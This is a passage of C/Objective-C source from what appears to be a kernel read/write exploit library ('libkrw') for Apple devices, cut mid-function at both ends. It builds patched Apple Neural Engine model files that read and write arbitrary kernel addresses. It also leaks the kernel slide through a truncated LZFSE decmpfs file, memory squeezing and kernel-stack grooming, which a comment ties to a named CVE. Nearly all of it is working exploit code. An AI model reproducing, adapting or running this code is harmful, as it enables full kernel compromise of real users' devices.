        // H13/24A446 (subtype 4) compiler ships legacy MPS dialect 1.3.13;
        // try that first there, then fall back to the newer dialect. Other
        // architectures try the newer dialect first (same fallback pair).
        int legacy;
        if (gProfileExtra.hwx_cpusubtype == 4)
            legacy = (attempt % 2 == 0) ? 1 : 0;
        else
            legacy = (attempt == 1 || attempt == 3) ? 1 : 0;
        ph = krw_clone_load_once(data, tag, legacy, &model);
        if (ph && model) break;
    }
    if (!ph || !model) {
        krw_always_log("[libkrw] %s h12 clone load failed all attempts", tag);
        return 0;
    }
    gLastModel = model;
    gLastExt = nil;
    gLoadCount++;
    gModelLoadsSinceSettle++;
    if ((keepInGKeep || !gAutoUnload) && gKeep) [gKeep addObject:model];
    return ph;
}


static void krw_rotate_daemon_conn(void) {
    if (!gANEDaemonConn) return;
    @try {
        gLastModel = nil;
        gLastExt = nil;
        gDaemonConn = nil;
        usleep(50000);
        id obj = krw_new_daemon_conn();
        if (obj) {
            gDaemonConn = obj;
            gConnRotations++;
            krw_log("[libkrw] rotated daemon connection #%d", gConnRotations);
        }
        if (!gBenignModel && gConn != MACH_PORT_NULL) {
            IOServiceClose(gConn);
            gConn = MACH_PORT_NULL;
            io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                                           IOServiceMatching("ANEDriver"));
            if (svc) {
                kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &gConn);
                IOObjectRelease(svc);
                if (kr != KERN_SUCCESS) gConn = MACH_PORT_NULL;
            }
        }
    } @catch (NSException *e) {
        krw_log("[libkrw] rotate exception: %s", e.reason.UTF8String);
    }
}

static uint64_t krw_load_model_path_direct(const char *path, const char *tag, int keepInGKeep) {
    if (!gDaemonConn) return 0;
    if (gModelLoadsSinceSettle >= KRW_MODEL_PACE_LOADS) {
        krw_log("[libkrw] model load rotate (%d loads)", gModelLoadsSinceSettle);
        krw_rotate_daemon_conn();
        usleep(KRW_MODEL_PACE_USEC);
        gModelLoadsSinceSettle = 0;
    }
    NSString *pstr=[NSString stringWithUTF8String:path];
    NSURL *url=[NSURL fileURLWithPath:pstr];
    // Terminus uses statsMask=2 (perTdStats) and no InMemoryModelIsCached.
    NSDictionary *opts=@{ @"kANEFModelType":@"kANEFModelPreCompiled",
                          @"kANEFPerformanceStatsMask":@2 };
    static const useconds_t backoff_us[4] = { 0, 350000, 900000, 1700000 };
    uint64_t ph=0;
    long w=1; BOOL replied=NO, suc=NO; id lastModel=nil, lastExt=nil;
    for (int attempt=0; attempt<4; attempt++) {
        if (attempt>0) {
            useconds_t wait_us = backoff_us[attempt];
            krw_log("[libkrw] %s load retry %d backoff %u ms", tag, attempt,
                    (unsigned)(wait_us / 1000));
            usleep(wait_us);
            krw_rotate_daemon_conn();
        }
        if (!gDaemonConn) break;
        NSString *mkey=[NSString stringWithFormat:@"krw_%llu",(unsigned long long)++gModelSeq];
        id model=((id(*)(id,SEL,id,id))objc_msgSend)((id)gANEModel,
                  sel_registerName("modelAtURL:key:"), url, mkey);
        if (!model) continue;
        NSError *err=nil; id ext=nil;
        if (gSandboxHelper) {
            SEL sExtModel=sel_registerName("issueSandboxExtensionForModel:error:");
            if ([gSandboxHelper respondsToSelector:sExtModel]) {
                @try { ext=((id(*)(id,SEL,id,NSError **))objc_msgSend)((id)gSandboxHelper,sExtModel,model,&err); }
                @catch (NSException *e) { ext=nil; }
            }
            if (![ext isKindOfClass:[NSString class]]) {
                SEL sExtPath=sel_registerName("issueSandboxExtensionForPath:error:");
                if ([gSandboxHelper respondsToSelector:sExtPath]) {
                    err=nil;
                    @try { ext=((id(*)(id,SEL,id,NSError **))objc_msgSend)((id)gSandboxHelper,sExtPath,pstr,&err); }
                    @catch (NSException *e) { ext=nil; }
                }
            }
        }
        if (![ext isKindOfClass:[NSString class]]) ext=nil;
        __block BOOL replied2=NO, suc2=NO; __block uint64_t ph3=0, x2=0, x3=0;
        __block dispatch_semaphore_t sem=dispatch_semaphore_create(0);
        void (^reply)(BOOL, uint64_t, uint64_t) = ^(BOOL s, uint64_t a2, uint64_t a3) {
            suc2=s; x2=a2; x3=a3; ph3=a3; replied2=YES; dispatch_semaphore_signal(sem);
        };
        @try {
            ((void(*)(id,SEL,id,id,id,uint32_t,id))objc_msgSend)(
                gDaemonConn, sel_registerName("loadModel:sandboxExtension:options:qos:withReply:"),
                model, ext, opts, 21u, reply);
        } @catch (NSException *e) {
            krw_log("[libkrw] %s XPC exception", tag);
            continue;
        }
        w=dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,(int64_t)30*NSEC_PER_SEC));
        replied=replied2; suc=suc2; ph=ph3;
        if (w==0 && replied && suc && ph) {
            lastModel=model; lastExt=ext;
            break;
        }
        krw_log("[libkrw] %s load attempt %d failed w=%ld replied=%d suc=%d ph=0x%llx a2=0x%llx a3=0x%llx", tag, attempt, w, replied, suc, (unsigned long long)ph, (unsigned long long)x2, (unsigned long long)x3);
    }
    if (!ph && lastModel) {
        @try {
            SEL sPH=sel_registerName("programHandle");
            if ([lastModel respondsToSelector:sPH]) ph=((uint64_t(*)(id,SEL))objc_msgSend)(lastModel,sPH);
        } @catch (NSException *e) { ph=0; }
    }
    if (w!=0 || !replied || !suc || !ph) {
        krw_log("[libkrw] %s load failed w=%ld replied=%d suc=%d ph=0x%llx", tag,w,replied,suc,(unsigned long long)ph);
        return 0;
    }
    gLastModel = lastModel;
    gLastExt = lastExt;
    gLoadCount++;
    gModelLoadsSinceSettle++;
    if ((keepInGKeep || !gAutoUnload) && gKeep) {
        [gKeep addObject:lastModel];
        if (lastExt) [gKeep addObject:lastExt];
    }
    return ph;
}

static uint64_t krw_load_model_path(const char *path, const char *tag, int keepInGKeep) {
    if (gUseCloneTransport) return krw_load_model_path_clone(path, tag, keepInGKeep);
    uint64_t ph = krw_load_model_path_direct(path, tag, keepInGKeep);
    if (ph) return ph;
    uint32_t subtype = gProfileExtra.hwx_cpusubtype;
    if (gCloneTransportAvailable && gANEClient && gCloneToken[0] &&
        subtype >= 1 && subtype <= 11) {
        krw_always_log("[libkrw] direct load failed for subtype=%u; switching to compiler-clone transport arch=%s token=%s",
                       subtype, gCloneArch, gCloneToken);
        gUseCloneTransport = 1;
        return krw_load_model_path_clone(path, tag, keepInGKeep);
    }
    return 0;
}

static int krw_unload_model_obj(id model) {
    if (!model) return -1;
    if (gUseCloneTransport && gANEClient) {
        NSError *err = nil;
        BOOL ok = NO;
        NSDictionary *opts = @{ @"kANEFModelType": @"kANEFModelPreCompiled",
                                @"kANEFPerformanceStatsMask": @2 };
        @try {
            ok = ((BOOL(*)(id,SEL,id,id,unsigned int,NSError **))objc_msgSend)(
                gANEClient, sel_registerName("unloadModel:options:qos:error:"),
                model, opts, gANEQoS, &err);
        } @catch (NSException *e) {
            krw_log("[libkrw] h12 unload exception: %s", e.reason.UTF8String ?: "?");
            return -1;
        }
        if (!ok) krw_log("[libkrw] h12 unload failed err=%s", [[err description] UTF8String] ?: "?");
        return ok ? 0 : -1;
    }
    if (!gDaemonConn) return -1;
    __block BOOL replied=NO; __block BOOL suc=NO;
    dispatch_semaphore_t sem=dispatch_semaphore_create(0);
    void (^reply)(BOOL, id) = ^(BOOL s, id err) {
        (void)err; suc=s; replied=YES; dispatch_semaphore_signal(sem);
    };
    @try {
        ((void(*)(id,SEL,id,id,uint32_t,id))objc_msgSend)(
            gDaemonConn, sel_registerName("unloadModel:options:qos:withReply:"),
            model, @{}, 21u, reply);
    } @catch (NSException *e) {
        krw_log("[libkrw] unload exception: %s", e.reason.UTF8String);
        return -1;
    }
    long w=dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,(int64_t)5*NSEC_PER_SEC));
    if (w!=0 || !replied || !suc) krw_log("[libkrw] unload w=%ld replied=%d suc=%d", w, replied, suc);
    return (w==0 && replied && suc) ? 0 : -1;
}

static void krw_unload_op_model(void) {
    if (!gAutoUnload) return;
    if (gOpModel) {
        krw_unload_model_obj(gOpModel);
        gOpModel=nil; gOpExt=nil;
    }
}

static void krw_unload_benign_model(void) {
    if (gBenignModel) {
        krw_unload_model_obj(gBenignModel);
        gBenignModel=nil; gBenignExt=nil;
    }
    if (gKeep) [gKeep removeAllObjects];
}

static int krw_write_all(int fd, const void *buf, size_t len) {
    const uint8_t *p=(const uint8_t *)buf; size_t left=len;
    while (left>0) { ssize_t n=write(fd,p,left); if (n<=0) return -1; p+=n; left-=(size_t)n; }
    return 0;
}

static uint64_t krw_emit_and_load(NSMutableData *md, const char *tag, int keepInGKeep) {
    if (!md || md.length < 0x4800) return 0;
    char path[PATH_MAX];
    snprintf(path,sizeof(path),"%s/krw_%llu_%ld.hwx",gTmpDir,(unsigned long long)++gModelSeq,(long)krw_sys_getpid());
    int fd=open(path,O_CREAT|O_TRUNC|O_WRONLY,0644);
    if (fd<0) { krw_log("[libkrw] open write fail %s errno=%d",path,errno); return 0; }
    int wr=krw_write_all(fd, md.bytes, md.length);
    close(fd);
    if (wr!=0) { krw_log("[libkrw] write fail %s errno=%d",path,errno); unlink(path); return 0; }
    krw_log("[libkrw] model file %s written len=%lu tag=%s",path,(unsigned long)md.length,tag);
    uint64_t ph=krw_load_model_path(path,tag,keepInGKeep);
    krw_log("[libkrw] model load ret ph=0x%llx tag=%s",(unsigned long long)ph,tag);
    if (!ph) { unlink(path); return 0; }
    unlink(path);
    if (keepInGKeep) { gBenignModel=gLastModel; gBenignExt=gLastExt; gOpModel=nil; gOpExt=nil; }
    else if (!gAutoUnload) { gOpModel=nil; gOpExt=nil; }
    else { gOpModel=gLastModel; gOpExt=gLastExt; }
    return ph;
}

// Patch planar-map plane-id P slots and payload words using the per-build
// patch_offsets and slot/delta map from signed profile.ane_template.
static void krw_patch_read_planar(uint8_t *b) {
    uint32_t p0=gProfileExtra.at_slots_x21_lo, p1=gProfileExtra.at_slots_x21_hi;
    uint32_t p2=gProfileExtra.at_slots_x20_add, p3=gProfileExtra.at_slots_x28_add;
    memcpy(b+gProfileExtra.po_r_p_x21_lo,&p0,4);
    memcpy(b+gProfileExtra.po_r_p_x21_hi,&p1,4);
    memcpy(b+gProfileExtra.po_r_p_x20_add,&p2,4);
    memcpy(b+gProfileExtra.po_r_p_x28_add,&p3,4);
}

static uint64_t krw_load_read_model(uint64_t T) {
    if (gKrwMteCarrierOnly) return 0;
    if (!gTpl21 || gTpl21.length < 0x4800 || !gProfileExtra.ane_template_valid) return 0;
    uint64_t V=T-gProfileExtra.at_read_v_sub;
    uint32_t vlo=(uint32_t)V, vhi=(uint32_t)(V>>32);
    uint32_t d20=gProfileExtra.at_read_delta20;
    uint32_t d28=gProfileExtra.at_read_delta28;
    uint8_t *b=(uint8_t *)gTpl21.mutableBytes;
    krw_patch_read_planar(b);
    memcpy(b+gProfileExtra.po_r_v64_lo,&vlo,4); memcpy(b+gProfileExtra.po_r_v64_hi,&vhi,4);
    memcpy(b+gProfileExtra.po_r_delta20,&d20,4); memcpy(b+gProfileExtra.po_r_delta28,&d28,4);
    return krw_emit_and_load(gTpl21,"kr",0);
}

static uint64_t krw_load_benign_model(void) {
    if (gKrwMteCarrierOnly) return 0;
    if (!gTpl21 || gTpl21.length < 0x4800 || !gProfileExtra.ane_template_valid) return 0;
    uint32_t vlo=gProfileExtra.at_benign_v64_low, vhi=gProfileExtra.at_benign_v64_high;
    // Benign profile delta28=8 stores benign V64 (0x100000001) into
    // resource+0x1f28, which makes ANE_ProgramPrepare classify the cached
    // resource as a >=1GiB "large network" and later dereference its dangling
    // resource+0xa0. Use profile write.delta28 (0x18) so the benign value
    // lands in the safe scratch slot and resource+0x1f28 stays natural.
    uint32_t d20=gProfileExtra.at_benign_delta20;
    uint32_t d28=gProfileExtra.at_write_delta28 ? gProfileExtra.at_write_delta28 : gProfileExtra.at_benign_delta28;
    uint8_t *b=(uint8_t *)gTpl21.mutableBytes;
    krw_patch_read_planar(b);
    memcpy(b+gProfileExtra.po_r_v64_lo,&vlo,4); memcpy(b+gProfileExtra.po_r_v64_hi,&vhi,4);
    memcpy(b+gProfileExtra.po_r_delta20,&d20,4); memcpy(b+gProfileExtra.po_r_delta28,&d28,4);
    return krw_emit_and_load(gTpl21,"krb",1);
}

static uint64_t krw_load_write_model(uint64_t T, uint64_t V) {
    if (gKrwMteCarrierOnly) return 0;
    if (!gTpl23 || gTpl23.length < 0x4800 || !gProfileExtra.ane_template_valid) return 0;
    uint8_t *b=(uint8_t *)gTpl23.mutableBytes;
    uint32_t tlo=(uint32_t)T, thi=(uint32_t)(T>>32), vlo=(uint32_t)V, vhi=(uint32_t)(V>>32), z=0;
    uint32_t p0=gProfileExtra.at_slots_x20_lo, p1=gProfileExtra.at_slots_x20_hi;
    uint32_t p2=gProfileExtra.at_slots_x21_lo, p3=gProfileExtra.at_slots_x21_hi;
    uint32_t p4=gProfileExtra.at_slots_x28_add, p5=gProfileExtra.at_slots_x20_add;
    uint32_t d18=gProfileExtra.at_write_delta28, d20=gProfileExtra.at_write_delta20;
    memcpy(b+gProfileExtra.po_w_p_x20_lo,&p0,4);
    memcpy(b+gProfileExtra.po_w_x20_lo_value,&tlo,4);
    memcpy(b+gProfileExtra.po_w_x20_lo_zero,&z,4);
    memcpy(b+gProfileExtra.po_w_p_x20_hi,&p1,4);
    memcpy(b+gProfileExtra.po_w_x20_hi_value,&thi,4);
    memcpy(b+gProfileExtra.po_w_x20_hi_zero,&z,4);
    memcpy(b+gProfileExtra.po_w_p_x21_lo,&p2,4);
    memcpy(b+gProfileExtra.po_w_x21_lo_value,&vlo,4);
    memcpy(b+gProfileExtra.po_w_x21_lo_zero,&z,4);
    memcpy(b+gProfileExtra.po_w_p_x21_hi,&p3,4);
    memcpy(b+gProfileExtra.po_w_x21_hi_value,&vhi,4);
    memcpy(b+gProfileExtra.po_w_x21_hi_zero,&z,4);
    memcpy(b+gProfileExtra.po_w_p_x28_add,&p4,4);
    memcpy(b+gProfileExtra.po_w_x28_add_zero,&z,4);
    memcpy(b+gProfileExtra.po_w_x28_add_value,&d18,4);
    memcpy(b+gProfileExtra.po_w_p_x20_add,&p5,4);
    memcpy(b+gProfileExtra.po_w_x20_add_zero,&d20,4);
    memcpy(b+gProfileExtra.po_w_x20_add_zero2,&d20,4);
    return krw_emit_and_load(gTpl23,"kw",0);
}

static size_t gSel0InSize = 0x88;
static size_t gSel0OutSize = 0x88;
static int gSel0Probed = 0;

static kern_return_t krw_sel0_call_sizes(uint64_t ph, uint8_t out[0x88],
                                         size_t inSize, size_t outSize) {
    if (inSize == 0 || inSize > 0x400 || outSize == 0 || outSize > 0x400) {
        return (kern_return_t)0xe00002c2;
    }
    uint8_t *in = calloc(1, inSize);
    uint8_t tmp[0x400];
    if (!in) return KERN_RESOURCE_SHORTAGE;
    memcpy(in, &ph, sizeof(ph));
    memset(tmp, 0xcc, sizeof(tmp));
    size_t os = outSize;
    kern_return_t kr = IOConnectCallStructMethod(gConn, 0, in, inSize, tmp, &os);
    if (out) memcpy(out, tmp, 0x88);
    free(in);
    return kr;
}

static kern_return_t krw_sel0(uint64_t ph, uint8_t out[0x88]) {
    memset(out, 0xcc, 0x88);
    const kern_return_t kBadArg = (kern_return_t)0xe00002c2; // kIOReturnBadArgument
    kern_return_t kr = krw_sel0_call_sizes(ph, out, gSel0InSize, gSel0OutSize);
    if (kr != kBadArg || gSel0Probed) return kr;
    // Beta ANE kexts (e.g. 24A5355q/24A5370h) can keep selector 0 but change
    // the user-client struct size, so a successfully loaded benign model then
    // returns kIOReturnBadArgument. Probe structural sizes once instead of
    // hardcoding a build/device gate; keep the first size that succeeds.
    gSel0Probed = 1;
    static const size_t sizes[] = {
        0x88, 0x80, 0x90, 0x78, 0x70, 0x60, 0x50, 0x40,
        0xa0, 0x100, 0x20, 0x10, 0x8, 0x18, 0x28, 0x30, 0x38, 0x48, 0x58, 0x68
    };
    kern_return_t last = kr;
    for (size_t i = 0; i < sizeof(sizes)/sizeof(sizes[0]); i++) {
        size_t s = sizes[i];
        kr = krw_sel0_call_sizes(ph, out, s, 0x88);
        if (kr == KERN_SUCCESS) {
            gSel0InSize = s; gSel0OutSize = 0x88;
            krw_always_log("[libkrw] sel0 struct size adapted in=0x%zx out=0x%zx",
                           gSel0InSize, gSel0OutSize);
            return kr;
        }
        last = kr;
        if (s != 0x88) {
            kr = krw_sel0_call_sizes(ph, out, s, s);
            if (kr == KERN_SUCCESS) {
                gSel0InSize = s; gSel0OutSize = s;
                krw_always_log("[libkrw] sel0 struct size adapted in=0x%zx out=0x%zx",
                               gSel0InSize, gSel0OutSize);
                return kr;
            }
            last = kr;
        }
    }
    krw_always_log("[libkrw] sel0 struct size probe failed kr=0x%x", (unsigned)last);
    return last;
}

static int krw_read_once_raw(uint64_t T, uint64_t *out80) {
    uint64_t ph=krw_load_read_model(T);
    if (!ph) { krw_unload_op_model(); return -1; }
    uint8_t out[0x88];
    kern_return_t kr=krw_sel0(ph,out);
    krw_unload_op_model();
    if (kr!=KERN_SUCCESS) return -2;
    uint64_t r=0; memcpy(&r,out+gProfileExtra.at_read_out_offset,8);
    if (out80) *out80=r;
    return 0;
}

// ---------------------------------------------------------------------------
// Slide pinning via truncated LZFSE decmpfs leak (type 11) + stack groom
// ---------------------------------------------------------------------------
#define KRW_LZ_SIZE_DEFAULT 65536u
#define KRW_LZ_SIZE_MAX (1u << 20)
#define KRW_LZ_PLAIN_DEFAULT 698u
#define KRW_LZ_PLAIN_MAX 4096u
#define KRW_LZ_CUT_DEFAULT 22u
#define KRW_LZ_MAXMISS_DEFAULT 64u
#define KRW_PIN_BUDGET_SEC 35.0

static int gLzFd = -1;
static void *gLzMap = MAP_FAILED;
static uint8_t gLzPlain[KRW_LZ_PLAIN_MAX];
static uint32_t gLzSize = KRW_LZ_SIZE_DEFAULT;
static uint32_t gLzMaxMiss = KRW_LZ_MAXMISS_DEFAULT;
static int gLzMsyncInvalidate = 1;
static char gLzPath[PATH_MAX];

static void krw_lz_teardown(void) {
    if (gLzMap != MAP_FAILED) { munmap(gLzMap, gLzSize); gLzMap = MAP_FAILED; }
    if (gLzFd >= 0) { close(gLzFd); gLzFd = -1; }
    if (gLzPath[0]) { unlink(gLzPath); gLzPath[0] = 0; }
}

static int krw_lz_setup(void) {
    if (gLzFd >= 0 && gLzMap != MAP_FAILED) return 0;
    uint32_t magic = gProfileExtra.sl_magic ? gProfileExtra.sl_magic : 0x636d7066u;
    uint32_t type = gProfileExtra.sl_type ? gProfileExtra.sl_type : 11u;
    uint32_t usize = gProfileExtra.sl_uncompressed_size ? gProfileExtra.sl_uncompressed_size
                                                        : KRW_LZ_SIZE_DEFAULT;
    uint32_t plain_len = gProfileExtra.sl_plain_len ? gProfileExtra.sl_plain_len
                                                    : KRW_LZ_PLAIN_DEFAULT;
    uint32_t cut = gProfileExtra.sl_cut ? gProfileExtra.sl_cut : KRW_LZ_CUT_DEFAULT;
    uint32_t max_miss = gProfileExtra.sl_max_miss ? gProfileExtra.sl_max_miss
                                                  : KRW_LZ_MAXMISS_DEFAULT;
    if (usize == 0 || usize > KRW_LZ_SIZE_MAX || plain_len == 0 ||
        plain_len > KRW_LZ_PLAIN_MAX || cut >= plain_len) {
        krw_always_log("[libkrw] leak lzfse bad profile params size=%u plain=%u cut=%u",
                       usize, plain_len, cut);
        return -1;
    }
    gLzSize = usize;
    gLzMaxMiss = max_miss;
    gLzMsyncInvalidate = gProfileExtra.slide_leak_valid ? (gProfileExtra.sl_msync_invalidate ? 1 : 0) : 1;
    unsigned char *stream = malloc((size_t)plain_len + 256);
    unsigned char *x = malloc(16 + (size_t)plain_len + 256);
    if (!stream || !x) { free(stream); free(x); return -1; }
    uint64_t usize64 = (uint64_t)usize;
    for (unsigned i = 0; i < plain_len; i++)
        gLzPlain[i] = (unsigned char)(0x80 + i % 26);
    size_t slen = compression_encode_buffer(stream, (size_t)plain_len + 256, gLzPlain,
                                           plain_len, NULL, COMPRESSION_LZFSE);
    if (slen <= (size_t)cut + 12 || memcmp(stream, "bvxn", 4) != 0) {
        krw_always_log("[libkrw] leak lzfse encode failed len=%zu", slen);
        free(stream); free(x);
        return -1;
    }
    slen -= cut;
    memcpy(x, &magic, 4);
    memcpy(x + 4, &type, 4);
    memcpy(x + 8, &usize64, 8);
    memcpy(x + 16, stream, slen);
    free(stream);
    snprintf(gLzPath, sizeof(gLzPath), "%s/leak_lz_%llu.file", gLeakDir,
             (unsigned long long)getpid());
    unlink(gLzPath);
    int fd = open(gLzPath, O_CREAT | O_TRUNC | O_RDWR, 0600);
    if (fd < 0) { free(x); return -2; }
    close(fd);
    errno = 0;
    int sx = setxattr(gLzPath, "com.apple.decmpfs", x, 16 + slen, 0, XATTR_NOFOLLOW);
    if (sx != 0) {
        int ffd = open(gLzPath, O_RDWR);
        if (ffd >= 0) {
            sx = fsetxattr(ffd, "com.apple.decmpfs", x, 16 + slen, 0, XATTR_NOFOLLOW);
            close(ffd);
        }
    }
    free(x);
    if (sx != 0 || chflags(gLzPath, 0x20) != 0) {
        krw_always_log("[libkrw] leak lzfse setup failed sx=%d errno=%d", sx, errno);
        unlink(gLzPath);
        return -3;
    }
    fd = open(gLzPath, O_RDONLY);
    if (fd < 0) { unlink(gLzPath); return -4; }
    void *map = mmap(NULL, gLzSize, PROT_READ, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) { close(fd); unlink(gLzPath); return -5; }
    gLzFd = fd;
    gLzMap = map;
    return 0;
}

static ssize_t krw_lz_read_once(uint8_t *buf) {
    if (gLzFd < 0 || gLzMap == MAP_FAILED) return -2;
    if (gLzMsyncInvalidate) msync(gLzMap, gLzSize, MS_INVALIDATE);
    return pread(gLzFd, buf, gLzSize, 0);
}

// Terminus-style memory squeeze: hold incompressible anonymous pages near the
// jetsam headroom so the pageout scan stays active and stack_collect() runs.
#define KRW_SQ_CHUNK_DEFAULT (16u << 20)
#define KRW_SQ_MARGIN_DEFAULT (384ull << 20)
static size_t gSqChunk = KRW_SQ_CHUNK_DEFAULT;
static size_t gSqMargin = KRW_SQ_MARGIN_DEFAULT;
static void **gSqPages = NULL;
static volatile int gSqCount = 0;
static int gSqCap = 0;
static volatile int gSqStop = 0;
static pthread_t gSqTid;
static int gSqThreadLive = 0;
static pthread_mutex_t gSqLock = PTHREAD_MUTEX_INITIALIZER;

static void krw_sq_fill(uint64_t *p, uint64_t x) {
    size_t seed = (1u << 20) / 8;
    for (size_t i = 0; i < seed; i++) {
        x ^= x << 13; x ^= x >> 7; x ^= x << 17;
        p[i] = x;
    }
    for (size_t o = seed; o < gSqChunk / 8; o += seed)
        memcpy(p + o, p, 1u << 20);
}

static void *krw_sq_sustain(void *v) {
    (void)v;
    while (!gSqStop) {
        for (int i = 0; i < gSqCount && !gSqStop; i++) {
            pthread_mutex_lock(&gSqLock);
            volatile uint64_t *q = i < gSqCount ? (volatile uint64_t *)gSqPages[i] : NULL;
            uint64_t acc = 0;
            for (size_t j = 0; q && j < gSqChunk / 8 && !gSqStop; j += 0x4000 / 8)
                acc += q[j];
            pthread_mutex_unlock(&gSqLock);
            (void)acc;
        }
        usleep(50 * 1000);
    }
    return NULL;
}

static size_t krw_squeeze(void) {
    if (gProfileExtra.slide_leak_valid && gProfileExtra.sl_groom_squeeze_chunk)
        gSqChunk = (size_t)gProfileExtra.sl_groom_squeeze_chunk;
    else
        gSqChunk = KRW_SQ_CHUNK_DEFAULT;
    if (gProfileExtra.slide_leak_valid && gProfileExtra.sl_groom_squeeze_margin)
        gSqMargin = (size_t)gProfileExtra.sl_groom_squeeze_margin;
    else
        gSqMargin = KRW_SQ_MARGIN_DEFAULT;
    size_t avail = os_proc_available_memory();
    if (!avail) { krw_always_log("[libkrw] squeeze skipped avail=0"); return 0; }
    uint64_t memsize = 0; size_t ml = sizeof(memsize);
    if (sysctlbyname("hw.memsize", &memsize, &ml, NULL, 0) != 0) memsize = 0;
    size_t cap_bytes = memsize ? (size_t)(memsize / 3) : (2ULL << 30);
    if (cap_bytes > (3ULL << 30)) cap_bytes = (3ULL << 30);
    if (cap_bytes < (256ULL << 20)) cap_bytes = (256ULL << 20);
    size_t usable = (avail > gSqMargin + gSqChunk) ? (avail - gSqMargin) : 0;
    if (usable > cap_bytes) usable = cap_bytes;
    int cap = (int)(usable / gSqChunk);
    if (cap < 1) { krw_always_log("[libkrw] squeeze skipped avail=%zuMB cap=%zuMB",
                                 avail >> 20, cap_bytes >> 20); return 0; }
    gSqCap = cap;
    gSqPages = calloc((size_t)gSqCap, sizeof(*gSqPages));
    if (!gSqPages) { gSqCap = 0; return 0; }
    krw_always_log("[libkrw] squeeze begin avail=%zuMB cap=%zuMB",
                   avail >> 20, cap_bytes >> 20);
    uint64_t x = 0x243F6A8885A308D3ULL ^ (uint64_t)getpid();
    double t0 = krw_now();
    while (gSqCount < gSqCap &&
           os_proc_available_memory() > gSqMargin + gSqChunk) {
        if (krw_now() - t0 > 4.0) {
            krw_always_log("[libkrw] squeeze time bound reached held=%d",
                           gSqCount * (int)(gSqChunk >> 20));
            break;
        }
        uint64_t *p = mmap(NULL, gSqChunk, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p == MAP_FAILED) break;
        krw_sq_fill(p, x ^ (uint64_t)gSqCount << 32);
        gSqPages[gSqCount++] = p;
        if ((gSqCount & 15) == 0) {
            krw_progress(0.17, "Grooming leak memory: %d MB held",
                         gSqCount * (int)(gSqChunk >> 20));
        }
    }
    gSqStop = 0;
    gSqThreadLive = (pthread_create(&gSqTid, NULL, krw_sq_sustain, NULL) == 0);
    return (size_t)gSqCount * (gSqChunk >> 20);
}

static void krw_squeeze_hold(void) {
    if (!gSqPages) return;
    size_t avail = os_proc_available_memory();
    if (avail < gSqMargin / 2 && gSqCount > 0) {
        pthread_mutex_lock(&gSqLock);
        munmap(gSqPages[--gSqCount], gSqChunk);
        gSqPages[gSqCount] = NULL;
        pthread_mutex_unlock(&gSqLock);
    } else if (avail > gSqMargin + gSqChunk && gSqCount < gSqCap) {
        uint64_t *p = mmap(NULL, gSqChunk, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p != MAP_FAILED) {
            krw_sq_fill(p, 0x9E3779B97F4A7C15ULL ^ (uint64_t)gSqCount << 32);
            pthread_mutex_lock(&gSqLock);
            gSqPages[gSqCount++] = p;
            pthread_mutex_unlock(&gSqLock);
        }
    }
}

static void krw_squeeze_release(void) {
    gSqStop = 1;
    if (gSqThreadLive) { pthread_join(gSqTid, NULL); gSqThreadLive = 0; }
    for (int i = 0; i < gSqCount; i++) munmap(gSqPages[i], gSqChunk);
    gSqCount = 0;
    free(gSqPages); gSqPages = NULL; gSqCap = 0;
}

// ---------------------------------------------------------------------------
// Slide pinning via CVE-2026-132412 leak (freed kernel-stack resolver)
//
// The LZFSE/decmpfs trigger reclaims freed 16 KiB kernel stack pages. Threads
// run one benign ANE selector-0 call, then park in a pipe read so their kernel
// stacks contain the sel0 return sites; closing the pipe releases the stacks,
// and the periodic stack_collect() tick hands the excess to the VM free list.
// A squeeze keeps the pageout scan active while the harvest thread leaks and
// votes saved return addresses from frame-record chains against the signed
// profile candidates.
// ---------------------------------------------------------------------------
#define KRW_KPAGE 16384u
#define KRW_KVA_MASK 0xFFFFFF0000000000ULL
#define KRW_PARK_DEFAULT 800
#define KRW_PARK_POOL_DEFAULT 1900
#define KRW_PARK_STACK_DEFAULT (16u * 1024u)
#define KRW_STACK_TICK_DEFAULT 5

static void krw_sel0_once_raw(uint64_t ph, kern_return_t *out_kr) {
    uint8_t out[0x88];
    kern_return_t kr = krw_sel0(ph, out);
    if (out_kr) *out_kr=kr;
}

// ---- park pool: threads hold kernel stacks between a pipe close and the
// next semaphore wait (which blocks with a continuation and holds no stack).
static semaphore_t gParkGate = MACH_PORT_NULL;
static volatile int gParkRfd = -1, gParked = 0, gUnparked = 0;
static volatile int gParkMade = 0, gParkStop = 0;
static volatile uint64_t gParkPH = 0;
static volatile int gParkSel0Budget = 0;
static volatile int gParkSel0Ok = 0, gParkSel0Fail = 0;
static volatile uint32_t gParkFirstKr = 0;
static pthread_mutex_t gParkSel0Lock = PTHREAD_MUTEX_INITIALIZER;
static pthread_t *gParkThreads = NULL;
static int gParkCap = 0;

static void *krw_park_thread(void *v) {
    (void)v;
    char c;
    for (;;) {
        if (semaphore_wait(gParkGate) != KERN_SUCCESS) return NULL;
        if (gParkStop) return NULL;
        uint64_t ph=gParkPH;
        // Only a bounded number of threads run sel0, strictly serialized so
        // aned never runs concurrent selector-0 calls on the same programHandle.
        if (ph && __atomic_load_n(&gParkSel0Budget, __ATOMIC_SEQ_CST) > 0) {
            pthread_mutex_lock(&gParkSel0Lock);
            if (gParkSel0Budget > 0) {
                gParkSel0Budget--;
                kern_return_t kr = KERN_SUCCESS;
                krw_sel0_once_raw(ph, &kr);
                if (kr == KERN_SUCCESS) __sync_fetch_and_add(&gParkSel0Ok, 1);
                else { __sync_fetch_and_add(&gParkSel0Fail, 1); __sync_bool_compare_and_swap((uint32_t *)&gParkFirstKr, 0, (uint32_t)kr); }
            }
            pthread_mutex_unlock(&gParkSel0Lock);
        }
        __sync_fetch_and_add(&gParked, 1);
        (void)!read(gParkRfd, &c, 1);
        __sync_fetch_and_add(&gUnparked, 1);
    }
}

static int krw_park_grow(int n) {
    pthread_attr_t attr;
    if (!gParkGate &&
        semaphore_create(mach_task_self(), &gParkGate, SYNC_POLICY_FIFO, 0))
        return -1;
    int cap = (int)gProfileExtra.sl_groom_park_pool;
    if (cap <= 0) cap = KRW_PARK_POOL_DEFAULT;
    if (cap > 4096) cap = 4096;
    if (n > cap) n = cap;
    if (!gParkThreads) {
        gParkCap = cap;
